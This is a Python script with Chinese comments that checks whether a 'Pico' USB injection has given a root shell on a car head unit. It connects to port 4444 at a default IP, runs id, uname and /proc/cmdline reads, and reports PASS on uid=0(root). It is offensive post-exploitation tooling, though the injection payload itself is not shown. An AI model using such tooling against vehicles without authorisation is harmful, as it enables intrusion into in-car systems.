#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
verify.py --- 自动验证 Pico 注入是否成功拿到 root

流程：
  1. 等待车机 4444 端口出现
  2. 连上后等 4 秒（关键握手时序）
  3. 依次执行若干命令，判断输出里是否有 uid=0(root)
  4. 打印 PASS / FAIL，并把完整记录写到 verify_result.txt

用法：
  python -u verify.py
  python -u verify.py --ip 192.168.137.25

前提：
  Pico 已插在车机 USB 口，且车机主机已重启过。
"""

import argparse
import io
import os
import socket
import sys
import time

DEFAULT_IP = "192.168.137.25"
PORT = 4444
WARMUP = 4.0
CONNECT_TIMEOUT = 240

CMDS = [
    "id",
    "uname -r",
    "cat /proc/cmdline | head -c 120",
    "echo VERIFY_OK",
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default=DEFAULT_IP)
    ap.add_argument("--timeout", type=int, default=CONNECT_TIMEOUT)
    args = ap.parse_args()

    log_path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "verify_result.txt")
    log = io.open(log_path, "w", encoding="utf-8", errors="replace")

    def both(msg):
        print(msg)
        log.write(msg + "\n")
        log.flush()

    both("[*] target %s:%d" % (args.ip, PORT))
    both("[*] 等待端口出现（最多 %d 秒）" % args.timeout)

    s = None
    t0 = time.time()
    while time.time() - t0 < args.timeout:
        try:
            c = socket.socket()
            c.settimeout(2.0)
            c.connect((args.ip, PORT))
            s = c
            break
        except Exception:
            try:
                c.close()
            except Exception:
                pass
            time.sleep(2)

    if not s:
        both("[FAIL] 端口 %d 一直未开放" % PORT)
        both("       检查：Pico 是否插在车机 / 主机是否重启过 / 网络是否互通")
        log.close()
        return 1

    both("[+] 已连接 %s" % time.strftime("%H:%M:%S"))
    both("[*] 等待 %.1f 秒握手 ..." % WARMUP)
    time.sleep(WARMUP)

    # 唤醒
    s.sendall(b"\n")
    time.sleep(0.8)
    try:
        s.settimeout(1.0)
        while True:
            if not s.recv(65535):
                break
    except Exception:
        pass

    ok = False
    for cmd in CMDS:
        s.sendall(cmd.encode() + b"\n")
        time.sleep(1.4)
        buf = b""
        s.settimeout(3.0)
        try:
            while True:
                d = s.recv(65535)
                if not d:
                    break
                buf += d
                if len(buf) > 200000:
                    break
        except Exception:
            pass
        txt = buf.decode("utf-8", "replace")
        both("\n$ %s" % cmd)
        both(txt.rstrip())
        if cmd == "id" and "uid=0(root)" in txt:
            ok = True

    try:
        s.close()
    except Exception:
        pass

    if ok:
        both("\n[PASS] 已获得 root shell (uid=0(root))")
        log.close()
        return 0
    else:
        both("\n[FAIL] 连上了但没拿到 root（可能命令发得太早或 f i f o 异常）")
        both("       重试：拔插 Pico + 重启主机")
        log.close()
        return 2


if __name__ == "__main__":
    sys.exit(main())
